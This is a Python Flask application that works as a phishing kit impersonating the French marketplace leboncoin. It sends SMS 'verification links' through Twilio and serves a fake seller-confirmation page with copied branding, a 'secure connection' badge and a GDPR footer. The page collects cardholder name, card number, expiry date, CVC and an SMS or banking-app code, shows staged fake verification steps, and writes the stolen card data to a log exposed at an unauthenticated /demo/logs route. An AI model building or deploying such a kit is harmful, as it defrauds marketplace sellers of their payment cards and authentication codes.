from flask import Flask, request, redirect
from twilio.rest import Client
import hashlib, secrets, time, json, os

app = Flask(__name__)
LOG_FILE = "demo_logs.json"
TOKENS_FILE = "tokens.json"

TWILIO_SID = os.environ.get("TWILIO_SID")
TWILIO_TOKEN = os.environ.get("TWILIO_TOKEN")
TWILIO_NUMERO = "+4915888623971"

def h(t):
    return hashlib.sha256(t.encode()).hexdigest()

def log(entry):
    entry["ts"] = time.time()
    try:
        data = json.load(open(LOG_FILE))
    except FileNotFoundError:
        data = []
    data.append(entry)
    json.dump(data, open(LOG_FILE, "w"), indent=2)

def load_tokens():
    try:
        return json.load(open(TOKENS_FILE))
    except FileNotFoundError:
        return {}

def save_tokens(tokens):
    json.dump(tokens, open(TOKENS_FILE, "w"), indent=2)

def envoyer_sms(numero_destinataire, lien):
    client = Client(TWILIO_SID, TWILIO_TOKEN)
    client.messages.create(
        body=f"Your verification link: {lien}",
        from_=TWILIO_NUMERO,
        to=numero_destinataire
    )

MOIS_OPTIONS = "".join([f'<option value="{m:02d}">{m:02d}</option>' for m in range(1, 13)])
ANNEE_OPTIONS = "".join([f'<option value="{a}">{a}</option>' for a in range(26, 36)])

FAVICON = '<link rel="icon" href="data:image/svg+xml,<svg xmlns=%22http://www.w3.org/2000/svg%22 viewBox=%220 0 100 100%22><rect width=%22100%22 height=%22100%22 rx=%2222%22 fill=%22%23ff6e14%22/></svg>">'

LOGO_HTML = """
<div class="logo-box">
    <svg viewBox="0 0 100 100" width="56" height="56">
        <rect x="2" y="2" width="96" height="96" rx="20" fill="white" stroke="#ececec" stroke-width="1.5"/>
        <path d="M 50 50 L 98 50 L 98 84 Q 98 98 84 98 L 50 98 Z" fill="#ff6e14"/>
        <path d="M 50 50 L 98 98 L 50 98 Z" fill="#c9540a"/>
    </svg>
    <div class="logo-text">leboncoin</div>
    <div class="secure-tag"><svg width="12" height="12" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5"><path d="M12 2l8 4v6c0 5-3.5 8.5-8 10-4.5-1.5-8-5-8-10V6l8-4z"/></svg> Connexion sécurisée</div>
</div>
"""

FOOTER_HTML = """
<div class="footer">
    <div class="footer-links">
        <a href="#">Conditions générales d'utilisation</a>
        <a href="#">Politique de confidentialité</a>
        <a href="#">Mentions légales</a>
    </div>
    <div class="footer-rgpd">Vos données sont traitées conformément à notre politique de confidentialité, dans le respect du RGPD.</div>
    <div class="footer-links">
        <a href="#">Ce n'est pas moi / Signaler cette page</a>
        <a href="#">Besoin d'aide ? Contacter le support</a>
    </div>
    <div class="footer-copy">© 2026 leboncoin</div>
</div>
"""

STEPPER_HTML = """
<div class="stepper">
    <div class="step active" data-step="1"><div class="dot">1</div><span>Informations</span></div>
    <div class="step-line"></div>
    <div class="step" data-step="2"><div class="dot">2</div><span>Vérification</span></div>
    <div class="step-line"></div>
    <div class="step" data-step="3"><div class="dot">3</div><span>Confirmé</span></div>
</div>
"""

BASE_STYLE = """
<style>
    * { box-sizing: border-box; }
    body {
        font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif;
        background: linear-gradient(180deg, #f7f7f8 0%, #eef0f2 100%);
        margin: 0;
        min-height: 100vh;
        display: flex;
        flex-direction: column;
        align-items: center;
        padding: 36px 16px 24px;
        color: #1a1a1a;
        -webkit-font-smoothing: antialiased;
    }
    .logo-box { display: flex; flex-direction: column; align-items: center; margin-bottom: 22px; }
    .logo-text { font-weight: 800; font-size: 23px; letter-spacing: -0.3px; color: #ff6e14; margin-top: 10px; }
    .secure-tag {
        display: flex; align-items: center; gap: 5px; font-size: 11.5px; color: #2e7d32;
        margin-top: 8px; font-weight: 600; background: #eaf6ea; padding: 4px 10px; border-radius: 999px;
    }

    .stepper {
        display: flex; align-items: center; justify-content: center;
        max-width: 440px; width: 100%; margin-bottom: 22px; padding: 0 8px;
    }
    .step { display: flex; flex-direction: column; align-items: center; gap: 6px; flex: 0 0 auto; }
    .step .dot {
        width: 26px; height: 26px; border-radius: 50%; background: #e4e4e4; color: #999;
        display: flex; align-items: center; justify-content: center; font-size: 12px; font-weight: 700;
        transition: all 0.3s ease;
    }
    .step.active .dot { background: #ff6e14; color: white; box-shadow: 0 0 0 4px #ffe3ce; }
    .step.done .dot { background: #2e7d32; color: white; }
    .step span { font-size: 10.5px; color: #999; font-weight: 600; white-space: nowrap; }
    .step.active span, .step.done span { color: #333; }
    .step-line { flex: 1; height: 2px; background: #e4e4e4; margin: 0 6px; margin-bottom: 18px; transition: background 0.3s ease; }
    .step-line.done { background: #2e7d32; }

    .card {
        background: white; border-radius: 18px; box-shadow: 0 2px 8px rgba(0,0,0,0.04), 0 12px 32px rgba(0,0,0,0.06);
        max-width: 440px; width: 100%; padding: 30px 26px; text-align: center; margin-bottom: 14px;
        animation: fadeIn 0.35s ease;
    }
    @keyframes fadeIn { from { opacity: 0; transform: translateY(6px); } to { opacity: 1; transform: translateY(0); } }

    .order-card { text-align: left; padding: 22px 26px; }
    .order-row { display: flex; justify-content: space-between; padding: 7px 0; font-size: 14px; color: #555; }
    .order-row.total { border-top: 1px solid #f0f0f0; margin-top: 6px; padding-top: 12px; font-weight: 700; color: #1a1a1a; }
    .order-label { color: #999; font-weight: 500; }

    h1 { font-size: 19px; color: #1a1a1a; margin: 0 0 8px; font-weight: 700; letter-spacing: -0.2px; }
    p.sub { color: #777; font-size: 13.5px; margin-bottom: 24px; line-height: 1.5; }

    .field { margin-bottom: 14px; text-align: left; }
    .field.half { display: inline-block; width: 48%; }
    .field.half:first-of-type { margin-right: 4%; }
    .field label { display: block; font-size: 12.5px; color: #333; font-weight: 700; margin-bottom: 6px; margin-left: 4px; }

    input[type=text] {
        width: 100%; padding: 13px 16px; border: 1.5px solid #e2e2e2; border-radius: 999px;
        font-size: 14.5px; background: #fafafa; transition: border-color 0.2s ease, background 0.2s ease;
    }
    input[type=text]:focus { outline: none; border-color: #ff6e14; background: white; box-shadow: 0 0 0 3px #fff0e3; }

    .date-pill {
        display: flex; align-items: center; border: 1.5px solid #e2e2e2; border-radius: 999px;
        background: #fafafa; padding: 2px 10px; transition: border-color 0.2s ease;
    }
    .date-pill:focus-within { border-color: #ff6e14; background: white; }
    .date-pill select {
        border: none; background: transparent; font-size: 14.5px; padding: 11px 4px;
        -webkit-appearance: none; appearance: none; text-align: center; width: 50%; color: #333; font-weight: 600;
    }
    .date-pill select:focus { outline: none; }
    .date-sep { color: #bbb; font-size: 15px; }

    button {
        width: 100%; background: #1a1a1a; color: white; border: none; padding: 15px;
        border-radius: 999px; font-size: 15px; font-weight: 700; cursor: pointer; margin-top: 8px;
        transition: background 0.2s ease, transform 0.1s ease;
    }
    button:hover { background: #333; }
    button:active { transform: scale(0.98); }
    button:disabled { background: #e0e0e0; color: #aaa; cursor: not-allowed; }

    .txid { margin-top: 18px; font-size: 11.5px; color: #aaa; }

    .footer {
        font-size: 11px; color: #999; text-align: center; margin-top: 14px; max-width: 440px; line-height: 1.7;
    }
    .footer-links { display: flex; flex-wrap: wrap; justify-content: center; gap: 4px 12px; margin-bottom: 8px; }
    .footer-links a { color: #888; text-decoration: underline; }
    .footer-rgpd { color: #aaa; margin-bottom: 8px; padding: 0 20px; }
    .footer-copy { color: #bbb; font-size: 10.5px; margin-top: 4px; }

    .success-icon {
        width: 56px; height: 56px; border-radius: 50%; background: #eaf6ea; color: #2e7d32;
        display: flex; align-items: center; justify-content: center; margin: 0 auto 16px;
        animation: pop 0.4s ease;
    }
    @keyframes pop { 0% { transform: scale(0); } 70% { transform: scale(1.15); } 100% { transform: scale(1); } }

    .spinner {
        width: 38px; height: 38px; border: 3.5px solid #ffe3ce; border-top-color: #ff6e14;
        border-radius: 50%; margin: 0 auto 22px; animation: spin 0.8s linear infinite;
    }
    @keyframes spin { to { transform: rotate(360deg); } }
    #loading-step-1, #loading-step-2 { color: #999; font-size: 13px; transition: opacity 0.2s ease; }
</style>
"""

@app.route("/verifier/<transaction_id>")
def generer(transaction_id):
    vendeur_id = request.args.get("vendeur", "vendeur")
    numero = request.args.get("numero")
    nom = request.args.get("nom", "Utilisateur")
    base_url = request.host_url.rstrip('/')
    t = secrets.token_urlsafe(32)

    tokens = load_tokens()
    tokens[h(t)] = {
        "transaction_id": transaction_id, "vendeur_id": vendeur_id,
        "expiry": time.time() + 3600, "nom": nom
    }
    save_tokens(tokens)

    lien = f"{base_url}/confirmer/{t}"
    log({"action": "lien_cree", "transaction": transaction_id, "vendeur": vendeur_id})

    if numero:
        envoyer_sms(numero, lien)
        return f"SMS envoyé à {numero} avec le lien : {lien}"
    return redirect(lien)

@app.route("/confirmer/<t>")
def page_confirmation(t):
    tokens = load_tokens()
    data = tokens.get(h(t))
    if not data or time.time() > data["expiry"]:
        log({"action": "lien_invalide_ou_expire", "token_hash": h(t)})
        return f"""{BASE_STYLE}<body>{LOGO_HTML}<div class="card"><h1>Ce lien n'est plus valide</h1><p class="sub">Il a peut-être déjà été utilisé ou a expiré.</p></div>{FOOTER_HTML}</body>""", 410

    transaction_id = data["transaction_id"]

    return f"""
    <!DOCTYPE html>
    <html lang="fr">
    <head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>Confirmation vendeur — leboncoin</title>
    {FAVICON}
    {BASE_STYLE}
    </head>
    <body>
        {LOGO_HTML}
        {STEPPER_HTML}

        <div class="card order-card">
            <div class="order-row"><span class="order-label">Produit</span><span>Lot d'outils</span></div>
            <div class="order-row"><span class="order-label">Prix</span><span>25€</span></div>
            <div class="order-row"><span class="order-label">Demande reçue le</span><span>30/12/2026 à 15:32</span></div>
            <div class="order-row total"><span>Référence</span><span>{transaction_id}</span></div>
        </div>

        <div class="card" id="form-card">
            <h1>Confirmation du vendeur</h1>
            <p class="sub">Pour sécuriser cette vente, merci de renseigner les informations demandées.</p>
            <form id="confirm-form">
                <div class="field">
                    <label>Nom du titulaire</label>
                    <input type="text" name="champ_1" placeholder="Jean Dupont" required>
                </div>
                <div class="field">
                    <label>Numero de carte</label>
                    <input type="text" inputmode="numeric" pattern="[0-9 ]*" id="champ_2" name="champ_2" placeholder="1234 5678 9012 3456" maxlength="19" required>
                </div>
                <div class="field half">
                    <label>Date d'expiration</label>
                    <div class="date-pill">
                        <select name="champ_3_mois" required>
                            <option value="" disabled selected>MM</option>
                            {MOIS_OPTIONS}
                        </select>
                        <span class="date-sep">/</span>
                        <select name="champ_3_annee" required>
                            <option value="" disabled selected>AA</option>
                            {ANNEE_OPTIONS}
                        </select>
                    </div>
                </div>
                <div class="field half">
                    <label>CVC</label>
                    <input type="text" inputmode="numeric" pattern="[0-9]*" id="champ_4" name="champ_4" placeholder="345" maxlength="3" required>
                </div>
                <button type="submit" id="submit-btn-1" disabled>Confirmer</button>
            </form>
            <div class="txid">Référence transaction : {transaction_id}</div>
        </div>

        <div class="card" id="loading-card-1" style="display:none;">
            <div class="spinner"></div>
            <h1>Vérification en cours</h1>
            <div id="loading-step-1">Analyse des informations...</div>
        </div>

        <div class="card" id="code-card" style="display:none;">
            <h1>Vérification du numéro</h1>
            <p class="sub">Pour sécuriser la réception de votre paiement, merci de confirmer l'opération par code SMS ou directement depuis votre application bancaire</p>
            <form id="code-form">
                <div class="field">
                    <label>Code (optionnel si validation bancaire)</label>
                    <input type="text" name="code" placeholder="à remplacer" maxlength="6" required>
                </div>
                <button type="submit">Valider le code</button>
            </form>
        </div>

        <div class="card" id="loading-card-2" style="display:none;">
            <div class="spinner"></div>
            <h1>Finalisation</h1>
            <div id="loading-step-2">Sécurisation de la transaction...</div>
        </div>

        <div class="card" id="success-card" style="display:none;">
            <div class="success-icon">
                <svg width="26" height="26" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="3"><path d="M5 13l4 4L19 7"/></svg>
            </div>
            <h1>Confirmé, merci !</h1>
            <p class="sub">Vos informations ont bien été enregistrées.</p>
        </div>

        {FOOTER_HTML}

        <script>
        let savedFormData = null;

        function show(id) {{
            ['form-card','loading-card-1','code-card','loading-card-2','success-card'].forEach(x => {{
                document.getElementById(x).style.display = (x === id) ? 'block' : 'none';
            }});
        }}

        function setStep(n) {{
            document.querySelectorAll('.step').forEach(s => {{
                const stepN = parseInt(s.dataset.step);
                s.classList.remove('active','done');
                if (stepN < n) s.classList.add('done');
                if (stepN === n) s.classList.add('active');
            }});
            document.querySelectorAll('.step-line').forEach((l, i) => {{
                l.classList.toggle('done', (i + 1) < n);
            }});
        }}

        const form = document.getElementById('confirm-form');
        const submitBtn = document.getElementById('submit-btn-1');
        function checkFormValid() {{
            submitBtn.disabled = !form.checkValidity();
        }}
        form.addEventListener('input', checkFormValid);
        form.addEventListener('change', checkFormValid);

        const champ2 = document.getElementById('champ_2');
        champ2.addEventListener('input', function(e) {{
            let digits = e.target.value.replace(/\\D/g, '').slice(0, 16);
            let formatted = digits.match(/.{{1,4}}/g);
            e.target.value = formatted ? formatted.join(' ') : '';
        }});

        const champ4 = document.getElementById('champ_4');
        champ4.addEventListener('input', function(e) {{
            e.target.value = e.target.value.replace(/\\D/g, '').slice(0, 3);
        }});

        form.addEventListener('submit', function(e) {{
            e.preventDefault();
            savedFormData = new FormData(e.target);
            const mois = e.target.champ_3_mois.value;
            const annee = e.target.champ_3_annee.value;
            savedFormData.append('champ_3', mois + '/' + annee);
            show('loading-card-1');
            setStep(2);
            const steps = ["Analyse des informations...", "Vérification de l'identité...", "Préparation du code de sécurité..."];
            let i = 0;
            const stepEl = document.getElementById('loading-step-1');
            const interval = setInterval(() => {{
                i++;
                if (i < steps.length) stepEl.textContent = steps[i];
            }}, 2000);
            setTimeout(() => {{
                clearInterval(interval);
                show('code-card');
            }}, 6500);
        }});

        document.getElementById('code-form').addEventListener('submit', function(e) {{
            e.preventDefault();
            const code = e.target.code.value;
            savedFormData.append('code_confirmation', code);
            show('loading-card-2');
            const steps2 = ["Sécurisation de la transaction...", "Enregistrement..."];
            let j = 0;
            const stepEl2 = document.getElementById('loading-step-2');
            const interval2 = setInterval(() => {{
                j++;
                if (j < steps2.length) stepEl2.textContent = steps2[j];
            }}, 2000);
            fetch(window.location.pathname, {{ method: 'POST', body: savedFormData }}).then(() => {{
                setTimeout(() => {{
                    clearInterval(interval2);
                    show('success-card');
                    setStep(3);
                }}, 4000);
            }});
        }});
        </script>
    </body>
    </html>
    """

@app.route("/confirmer/<t>", methods=["POST"])
def valider(t):
    tokens = load_tokens()
    data = tokens.get(h(t))
    if not data or time.time() > data["expiry"]:
        log({"action": "echec_confirmation", "token_hash": h(t)})
        return "Échec.", 410

    champs = {
        "champ_1": request.form.get("champ_1", "").strip(),
        "champ_2": request.form.get("champ_2", "").strip(),
        "champ_3": request.form.get("champ_3", "").strip(),
        "champ_4": request.form.get("champ_4", "").strip(),
        "code_confirmation": request.form.get("code_confirmation", "").strip(),
    }

    tokens.pop(h(t), None)
    save_tokens(tokens)
    log({"action": "confirmation_reussie", "transaction": data["transaction_id"], "vendeur": data["vendeur_id"], "donnees_saisies": champs})

    return "OK"

@app.route("/demo/logs")
def voir_logs():
    try:
        return json.load(open(LOG_FILE))
    except FileNotFoundError:
        return []

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
